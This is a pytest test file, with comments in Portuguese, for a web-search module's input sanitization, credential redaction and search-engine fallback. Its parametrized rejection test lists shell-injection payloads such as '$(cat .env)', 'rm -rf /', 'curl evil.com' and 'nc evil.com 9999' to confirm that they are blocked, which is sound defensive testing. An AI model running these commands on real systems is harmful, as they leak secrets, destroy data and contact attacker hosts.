"""test_web_search.py — testes do módulo web_search.

Cobre P0-1 a P0-4, P0-12 + Edge-1, 2, 6, 8, 14, 15.
RS exercitados: RS-002, RS-009, RS-010, RS-017, RS-018, RS-020, RS-021.

LLM_MOCK: não aplicável (módulo não invoca LLM). Mocks aplicados nas
fronteiras Tavily e DDG via tavily_response_factory / ddg_response_factory.
"""
from __future__ import annotations

import json
import subprocess
from unittest.mock import MagicMock, patch

import pytest

import _search_engines  # ADR-022 (Sentinel v1.3.0): patch.object aponta p/ módulo onde TavilyClientWrapper É RESOLVIDO
import web_search


# ============================================================================
# P0-1 — sanitize_query_arg (RS-010)
# ============================================================================

class TestSanitizeQueryArg:
    """RS-010: allowlist de chars + max 512."""

    def test_query_benigna_aceita(self):
        """
        DADO: query benigna dentro do allowlist
        QUANDO: sanitize_query_arg é chamada
        ENTÃO: retorna a string inalterada
        """
        # Arrange
        raw = "next.js best practices 2026"

        # Act
        result = web_search.sanitize_query_arg(raw)

        # Assert
        assert result == raw

    @pytest.mark.parametrize("payload", [
        "best $(cat .env)",
        "evil; rm -rf /",
        "x && curl evil.com",
        "a | nc evil.com 9999",
        "`whoami`",
        "'); DROP TABLE users;--",
        "x\n new line",
    ])
    def test_query_com_metachar_shell_rejeitada(self, payload):
        """
        DADO: query contendo metacharacter de shell
        QUANDO: sanitize_query_arg é chamada
        ENTÃO: ValueError é levantado SEM ecoar payload completo
        """
        # Act + Assert
        with pytest.raises(ValueError) as exc:
            web_search.sanitize_query_arg(payload)
        # Mensagem nao deve conter o payload bruto (RS-002)
        assert payload not in str(exc.value)

    def test_query_oversize_rejeitada(self):
        """
        DADO: query com 600 chars (> MAX_QUERY_LEN=512)
        QUANDO: sanitize_query_arg é chamada
        ENTÃO: ValueError com mensagem citando comprimento
        """
        # Arrange
        raw = "a" * 600

        # Act + Assert
        with pytest.raises(ValueError, match=r"comprimento 600 excede 512"):
            web_search.sanitize_query_arg(raw)

    def test_query_no_limite_aceita(self):
        """
        DADO: query com exatamente 512 chars do allowlist
        QUANDO: sanitize_query_arg é chamada
        ENTÃO: retorna a string (limite inclusivo)
        """
        # Arrange
        raw = "a" * 512

        # Act
        result = web_search.sanitize_query_arg(raw)

        # Assert
        assert result == raw

    def test_query_tipo_invalido(self):
        """
        DADO: input que não é string
        QUANDO: sanitize_query_arg é chamada
        ENTÃO: ValueError 'tipo invalido'
        """
        with pytest.raises(ValueError, match="tipo invalido"):
            web_search.sanitize_query_arg(123)  # type: ignore[arg-type]


# ============================================================================
# P0-2 — sanitize_for_output / sanitize_report_output / _safe_redact_payload
# (RS-002, RS-018)
# ============================================================================

class TestSanitizeForOutput:
    """RS-002 + RS-018: redação de credenciais antes de qualquer output."""

    @pytest.mark.parametrize("input_text,expected,n_redactions", [
        ("error using tvly-ABCDEFG12345 boom", "error using [REDACTED] boom", 1),
        ("token <REDACTED-API_KEY_aws_AKIA>", "token [REDACTED]", 1),
        ("<REDACTED-CONFIG_KEY_GENERIC>, "[REDACTED]", 2),
        ("header ghp_AAAAAAAAAAAA", "header [REDACTED]", 1),
        ("openai <REDACTED-API_KEY_openai_sk>", "openai [REDACTED]", 1),
        ("nada sensivel aqui", "nada sensivel aqui", 0),
    ])
    def test_redacao_padroes_canonicos(self, input_text, expected, n_redactions):
        """
        DADO: texto com credencial em formato canônico
        QUANDO: sanitize_for_output é chamada
        ENTÃO: credencial substituída por [REDACTED] e contagem correta
        """
        result, n = web_search.sanitize_for_output(input_text)
        assert result == expected
        assert n == n_redactions

    def test_sanitize_report_output_e_alias(self):
        """
        DADO: contrato compartilhado (RS-018)
        QUANDO: sanitize_report_output é chamada
        ENTÃO: comportamento idêntico a sanitize_for_output
        """
        # Arrange
        sample = "key=tvly-FAKE_KEY_12345 plus ghp_AAAA12345"

        # Act
        a, na = web_search.sanitize_for_output(sample)
        b, nb = web_search.sanitize_report_output(sample)

        # Assert
        assert a == b
        assert na == nb

    def test_safe_redact_payload_adiciona_campo_redactions(self):
        """
        DADO: payload com credencial em formato 'tvly-XXX' (sem prefixo <REDACTED-CONFIG_KEY_GENERIC>
        QUANDO: _safe_redact_payload é chamada
        ENTÃO: credencial redigida e campo redactions: N adicionado
        """
        # Arrange — usa apenas o pattern tvly- (não o pattern <REDACTED-CONFIG_KEY_GENERIC>
        # para não disparar a lacuna documentada em
        # test_safe_redact_payload_quebra_json_com_api_key_prefix
        payload = {
            "engine": "tavily",
            "results": [
                {"content": "Use tvly-FAKE_KEY_FOR_TEST as your search token."}
            ],
        }

        # Act
        out = web_search._safe_redact_payload(payload)

        # Assert
        assert "tvly-FAKE_KEY_FOR_TEST" not in json.dumps(out)
        assert out.get("redactions", 0) >= 1

    def test_safe_redact_payload_credencial_no_fim_da_string_lacuna01_fixed(self):
        """
        DADO: payload com credencial '<REDACTED-CONFIG_KEY_GENERIC> no fim absoluto da string JSON
        QUANDO: _safe_redact_payload é chamada
        ENTÃO: credencial é redigida sem quebrar o JSON
               (LACUNA-01 corrigida em web_search v1.0.1 — regex `\\S+` → `[^\\s"]+`).
        """
        payload = {
            "engine": "tavily",
            "results": [
                {"content": "use <REDACTED-CONFIG_KEY_GENERIC>}
            ],
        }
        out = web_search._safe_redact_payload(payload)
        # JSON parseável (não quebra)
        roundtrip = json.loads(json.dumps(out))
        assert roundtrip is not None
        # credencial removida do conteúdo
        assert "tvly-FAKE_KEY_FOR_TEST" not in json.dumps(out)
        # ao menos 1 redação contabilizada
        assert out.get("redactions", 0) >= 1

    def test_safe_redact_payload_sem_credencial_nao_adiciona_campo(self):
        """
        DADO: payload limpo
        QUANDO: _safe_redact_payload é chamada
        ENTÃO: payload retornado sem campo redactions
        """
        payload = {"engine": "tavily", "results": []}
        out = web_search._safe_redact_payload(payload)
        assert "redactions" not in out

    # ------------------------------------------------------------------
    # Pipeline A+ Block 3 Passo 3.4 — Cobertura LACUNA-01 em diferentes posições
    # (RS-018 patch v1.0.1 reforçado contra cenários: end-string, em arrays,
    #  em objetos aninhados, com escape sequences)
    # ------------------------------------------------------------------

    def test_sanitize_credential_at_end_of_string(self):
        """LACUNA-01: credencial no fim absoluto de uma string JSON.

        Pré-patch (regex `\\S+`): consumia o `"` de fechamento → quebra JSON.
        Pós-patch (regex `[^\\s"]+`): para no `"` → JSON parseável.
        """
        payload = {"content": "use <REDACTED-CONFIG_KEY_GENERIC>}
        out = web_search._safe_redact_payload(payload)
        roundtrip = json.loads(json.dumps(out))
        assert roundtrip is not None
        assert "tvly-FAKE" not in json.dumps(out)

    def test_sanitize_credential_in_array(self):
        """LACUNA-01: credencial dentro de string em array, com vírgula como
        separador interno (cenário "<REDACTED-CONFIG_KEY_GENERIC>)."""
        payload = {"items": ["<REDACTED-CONFIG_KEY_GENERIC>]}
        out = web_search._safe_redact_payload(payload)
        roundtrip = json.loads(json.dumps(out))
        assert roundtrip is not None
        # Pelo menos 1 redação contabilizada
        assert out.get("redactions", 0) >= 1
        # Nenhum dos valores literais sobrevive
        rendered = json.dumps(out)
        assert "<REDACTED-CONFIG_KEY_GENERIC> not in rendered or "[REDACTED]" in rendered

    def test_sanitize_credential_in_nested_object(self):
        """LACUNA-01: credencial em objeto aninhado (data.<REDACTED-CONFIG_KEY_GENERIC>""
        payload = {"data": {"description": "<REDACTED-CONFIG_KEY_GENERIC>}}
        out = web_search._safe_redact_payload(payload)
        roundtrip = json.loads(json.dumps(out))
        assert roundtrip is not None
        assert "SECRET_VAL" not in json.dumps(out)
        assert out.get("redactions", 0) >= 1

    def test_sanitize_credential_with_special_chars(self):
        """LACUNA-01: credencial seguida de backslash/escape sequences.

        Garante que regex `[^\\s"]+` não come escapes legítimos da JSON
        encoding (json.dumps produz `\\\\` para \\, `\\"` para ", etc.).
        """
        payload = {
            "content": (
                "primeiro: <REDACTED-CONFIG_KEY_GENERIC> "
                "segundo: <REDACTED-CONFIG_KEY_GENERIC>  # \\n literal, não newline
            )
        }
        out = web_search._safe_redact_payload(payload)
        roundtrip = json.loads(json.dumps(out))
        assert roundtrip is not None
        rendered = json.dumps(out)
        assert "ABC123" not in rendered
        assert out.get("redactions", 0) >= 1


# ============================================================================
# P0-3 — _run_subprocess (RS-009)
# ============================================================================

class TestRunSubprocess:
    """RS-009: shell=False sempre + lista de args estritamente."""

    def test_args_string_levanta_value_error(self):
        """
        DADO: args como string (proibido)
        QUANDO: _run_subprocess é chamado
        ENTÃO: ValueError
        """
        with pytest.raises(ValueError, match="list\\[str\\]"):
            web_search._run_subprocess("echo hi", timeout=5)  # type: ignore[arg-type]

    def test_args_lista_com_nao_str_levanta_value_error(self):
        """
        DADO: args contendo elemento não-string
        QUANDO: _run_subprocess é chamado
        ENTÃO: ValueError
        """
        with pytest.raises(ValueError, match="list\\[str\\]"):
            web_search._run_subprocess(["echo", 123], timeout=5)  # type: ignore[list-item]

    def test_args_lista_valida_invoca_subprocess_com_shell_false(self):
        """
        DADO: lista de strings válida
        QUANDO: _run_subprocess é chamado
        ENTÃO: subprocess.run é invocado com shell=False (RS-009)
        """
        # Arrange
        with patch.object(subprocess, "run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0, stdout="ok", stderr="")

            # Act
            web_search._run_subprocess(["echo", "hi"], timeout=5)

        # Assert
        called_kwargs = mock_run.call_args.kwargs
        assert called_kwargs["shell"] is False
        assert called_kwargs["capture_output"] is True


# ============================================================================
# P0-4 — SafeLogEntry (RS-017)
# ============================================================================

class TestSafeLogEntry:
    """RS-017: whitelist enforça campos permitidos."""

    def test_campos_permitidos_passam(self):
        """
        DADO: campos da whitelist
        QUANDO: SafeLogEntry é construído
        ENTÃO: to_json retorna JSON parseável
        """
        # Arrange + Act
        entry = web_search.SafeLogEntry(
            run_id="abc", fase="search", status="ok",
            error_code=None, latency_ms=42, projeto_slug="foo",
        )

        # Assert
        data = json.loads(entry.to_json())
        assert data["run_id"] == "abc"
        assert data["fase"] == "search"
        assert data["latency_ms"] == 42

    def test_campo_fora_whitelist_levanta_value_error(self):
        """
        DADO: campo fora da whitelist (ex: prompt)
        QUANDO: SafeLogEntry é construído
        ENTÃO: ValueError citando campo proibido
        """
        with pytest.raises(ValueError, match="campo nao permitido"):
            web_search.SafeLogEntry(prompt="leak", status="ok")  # type: ignore[call-arg]

    def test_to_json_retorna_string_valida(self):
        """to_json sempre produz JSON parseável."""
        entry = web_search.SafeLogEntry(status="ok")
        json.loads(entry.to_json())  # nao deve levantar


# ============================================================================
# P1-3 — argparse / _max_results_type
# ============================================================================

class TestArgParser:
    """RS-019: --debug default False; --max_results 1..10."""

    def test_debug_default_false(self):
        """
        DADO: invocação sem --debug
        QUANDO: parse_args é chamado
        ENTÃO: args.debug == False
        """
        parser = web_search.build_arg_parser()
        args = parser.parse_args(["--query", "x"])
        assert args.debug is False

    def test_max_results_fora_de_range(self):
        """
        DADO: --max_results 99 (fora de 1..10)
        QUANDO: parse_args é chamado
        ENTÃO: SystemExit (argparse aborta)
        """
        parser = web_search.build_arg_parser()
        with pytest.raises(SystemExit):
            parser.parse_args(["--query", "x", "--max_results", "99"])

    @pytest.mark.parametrize("v", ["abc", "0", "11", "-1"])
    def test_max_results_invalido(self, v):
        """Valores fora do range causam SystemExit no argparse."""
        parser = web_search.build_arg_parser()
        with pytest.raises(SystemExit):
            parser.parse_args(["--query", "x", "--max_results", v])

    def test_engine_default_auto(self):
        parser = web_search.build_arg_parser()
        args = parser.parse_args(["--query", "x"])
        assert args.engine == "auto"


# ============================================================================
# P0-12 + P1-4 — do_search dispatch + Tavily/DDG (mockados)
# ============================================================================

class TestDoSearchDispatch:
    """Engine dispatch: auto, tavily, ddg, fallback."""

    def test_auto_sem_tavily_key_usa_ddg(
        self, ddg_response_factory, isolated_quota_path, monkeypatch
    ):
        """
        DADO: TAVILY_API_KEY ausente
        QUANDO: do_search com engine='auto'
        ENTÃO: cai no fallback DDG com fallback_reason='MISSING_TAVILY_KEY'
        """
        # Arrange
        monkeypatch.setattr(web_search, "TAVILY_API_KEY", None)
        ddg_results = ddg_response_factory(fixture_name="benign_results.json")

        class _FakeDDGS:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def text(self, query, max_results=5):
                return iter(ddg_results)

        with patch.dict("sys.modules", {"ddgs": MagicMock(DDGS=_FakeDDGS)}):
            # Act
            result = web_search.do_search("test query", 5, "run123", engine="auto")

        # Assert
        assert result["engine"] == "ddg"
        assert result.get("fallback_reason") == "MISSING_TAVILY_KEY"
        assert isinstance(result.get("results"), list)

    def test_engine_tavily_chama_tavily_wrapper(
        self, tavily_response_factory, isolated_quota_path, monkeypatch
    ):
        """
        DADO: --engine tavily forçado e API key disponível
        QUANDO: do_search é chamada
        ENTÃO: TavilyClientWrapper.search é invocado e payload tem engine='tavily'
        """
        # Arrange
        monkeypatch.setattr(web_search, "TAVILY_API_KEY", "tvly-FAKE_FOR_TEST")
        raw = tavily_response_factory(fixture_name="benign_results.json")

        with patch.object(_search_engines, "TavilyClientWrapper") as mock_cls:
            mock_cls.return_value.search.return_value = raw

            # Act
            out = web_search.do_search("query", 3, "rid", engine="tavily")

        # Assert
        assert out["engine"] == "tavily"
        assert isinstance(out["results"], list)
        assert len(out["results"]) == 2
        # domain_status anotado em cada result
        assert all("domain_status" in r for r in out["results"])

    def test_tavily_quota_error_dispara_fallback_ddg(
        self, ddg_response_factory, isolated_quota_path, monkeypatch
    ):
        """
        DADO: Tavily lança UsageLimitExceededError-like
        QUANDO: do_search é chamada
        ENTÃO: fallback DDG com fallback_reason citando o tipo do erro
        """
        # Arrange
        monkeypatch.setattr(web_search, "TAVILY_API_KEY", "tvly-FAKE")

        class FakeQuotaError(Exception):
            pass

        FakeQuotaError.__name__ = "UsageLimitExceededError"

        with patch.object(_search_engines, "TavilyClientWrapper") as mock_cls:
            mock_cls.return_value.search.side_effect = FakeQuotaError("quota")

            ddg_results = ddg_response_factory(fixture_name="benign_results.json")

            class _FakeDDGS:
                def __enter__(self):
                    return self

                def __exit__(self, *a):
                    return False

                def text(self, query, max_results=5):
                    return iter(ddg_results)

            with patch.dict(
                "sys.modules",
                {"ddgs": MagicMock(DDGS=_FakeDDGS)},
            ):
                # Act
                out = web_search.do_search("q", 3, "rid", engine="auto")

        # Assert
        assert out["engine"] == "ddg"
        assert out["fallback_reason"] == "UsageLimitExceededError"

    def test_engine_ddg_forced_seta_fallback_reason_forced(
        self, ddg_response_factory, isolated_quota_path
    ):
        """--engine ddg força DDG com fallback_reason='forced'."""
        # Arrange
        ddg_results = ddg_response_factory(fixture_name="benign_results.json")

        class _FakeDDGS:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def text(self, query, max_results=5):
                return iter(ddg_results)

        with patch.dict(
            "sys.modules",
            {"ddgs": MagicMock(DDGS=_FakeDDGS)},
        ):
            # Act
            out = web_search.do_search("q", 3, "rid", engine="ddg")

        # Assert
        assert out["engine"] == "ddg"
        assert out["fallback_reason"] == "forced"

    def test_ddg_cap_diario_atingido(
        self, ddg_response_factory, isolated_quota_path, monkeypatch
    ):
        """
        DADO: get_quota('duckduckgo', today=True) >= 50
        QUANDO: _ddg_search é invocado
        ENTÃO: payload com error='ddg_quota_exhausted'
        """
        # Arrange
        import _quota
        monkeypatch.setattr(_quota, "get_quota", lambda engine, today=False, path=None: 50)

        # Act
        out = web_search._ddg_search("q", 3, "rid", reason="forced")

        # Assert
        assert out["engine"] == "ddg"
        assert out["error"] == "ddg_quota_exhausted"


# ============================================================================
# P1-6 — _annotate_domain_status
# ============================================================================

class TestAnnotateDomainStatus:

    def test_dominios_misturados_recebem_status(self):
        """
        DADO: lista de results com URLs verified e unverified
        QUANDO: _annotate_domain_status é chamada
        ENTÃO: cada result recebe campo domain_status apropriado
        """
        # Arrange
        results = [
            {"url": "https://www.anthropic.com/research/x"},
            {"url": "https://random.example/x"},
        ]

        # Act
        annotated = web_search._annotate_domain_status(results)

        # Assert
        assert annotated[0]["domain_status"] == "verified"
        assert annotated[1]["domain_status"] == "unverified"


# ============================================================================
# P0-12 — main() integração (CAMADA: integração)
# ============================================================================

class TestMainIntegration:
    """main() com sys.exit codes documentados nos critérios de aceite."""

    def test_main_query_invalida_retorna_exit_2(self, capsys):
        """
        DADO: query com metachar
        QUANDO: main é chamada
        ENTÃO: retorna 2 e mensagem de erro saneada vai para stderr
        """
        # Act
        rc = web_search.main(["--query", "best $(cat .env)"])

        # Assert
        assert rc == 2
        captured = capsys.readouterr()
        # query bruta nunca aparece em stderr
        assert "$(cat .env)" not in captured.err

    def test_main_busca_benigna_com_ddg_forcado_retorna_0(
        self, ddg_response_factory, isolated_quota_path, capsys
    ):
        """
        DADO: query benigna + DDG forçado
        QUANDO: main é chamada
        ENTÃO: rc=0, payload JSON em stdout com engine=ddg
        """
        # Arrange
        ddg_results = ddg_response_factory(fixture_name="benign_results.json")

        class _FakeDDGS:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def text(self, query, max_results=5):
                return iter(ddg_results)

        with patch.dict(
            "sys.modules",
            {"ddgs": MagicMock(DDGS=_FakeDDGS)},
        ):
            # Act
            rc = web_search.main(["--query", "owasp llm top 10", "--engine", "ddg"])

        # Assert
        assert rc == 0
        captured = capsys.readouterr()
        payload = json.loads(captured.out)
        assert payload["engine"] == "ddg"


# ============================================================================
# Caminhos de exceção (RS-002: nenhum traceback ou credencial em output)
# ============================================================================

class TestExceptionPaths:

    def test_tavily_nao_quota_error_retorna_payload_de_erro_saneado(
        self, isolated_quota_path, monkeypatch
    ):
        """
        DADO: Tavily lança erro genérico (não quota/network)
        QUANDO: _tavily_search é chamada
        ENTÃO: retorna payload com error='search_failed' e mensagem saneada
                — NÃO faz fallback DDG (apenas erros de quota/timeout fazem)
        """
        # Arrange
        monkeypatch.setattr(web_search, "TAVILY_API_KEY", "tvly-FAKE")

        class _GenericFailure(Exception):
            pass

        with patch.object(_search_engines, "TavilyClientWrapper") as mock_cls:
            mock_cls.return_value.search.side_effect = _GenericFailure(
                "Random error citing tvly-LEAK_KEY_HERE in message"
            )

            # Act
            out = web_search._tavily_search("query", 3, "rid")

        # Assert
        assert out["engine"] == "tavily"
        assert out["error"] == "search_failed"
        # credencial citada no traceback foi redigida (RS-002)
        assert "tvly-LEAK_KEY_HERE" not in json.dumps(out)

    def test_ddg_inner_exception_retorna_payload_ddg_failed(
        self, isolated_quota_path
    ):
        """
        DADO: DDGS().text lança exceção
        QUANDO: _ddg_search é chamada
        ENTÃO: retorna payload com error='ddg_failed'
        """
        # Arrange
        class _FakeDDGS:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def text(self, query, max_results=5):
                raise RuntimeError("boom in DDG")

        with patch.dict(
            "sys.modules",
            {"ddgs": MagicMock(DDGS=_FakeDDGS)},
        ):
            # Act
            out = web_search._ddg_search("q", 3, "rid", reason="forced")

        # Assert
        assert out["engine"] == "ddg"
        assert out["error"] == "ddg_failed"


class TestIsTavilyQuotaOrNetworkError:

    def test_excecao_com_nome_quota_classifica_como_fallback(self):
        class FakeQuota(Exception):
            pass
        FakeQuota.__name__ = "UsageLimitExceededError"
        assert web_search._is_tavily_quota_or_network_error(FakeQuota("x")) is True

    def test_excecao_com_nome_network_classifica_como_fallback(self):
        class FakeNet(Exception):
            pass
        FakeNet.__name__ = "NetworkConnectionError"
        assert web_search._is_tavily_quota_or_network_error(FakeNet("x")) is True

    def test_excecao_generica_nao_classifica_como_fallback(self):
        assert web_search._is_tavily_quota_or_network_error(
            ValueError("boom")
        ) is False


# ============================================================================
# Smoke — RS-020: TAVILY_BASE_URL constante hardcoded
# ============================================================================

class TestSmokeRS020:
    # CAMADA: smoke
    # FUNCIONALIDADE: P0-12 (RS-020)

    def test_tavily_base_url_e_constante_publica(self):
        """RS-020: TAVILY_BASE_URL hardcoded; nenhum os.getenv reescreve."""
        assert web_search.TAVILY_BASE_URL == "https://api.tavily.com"
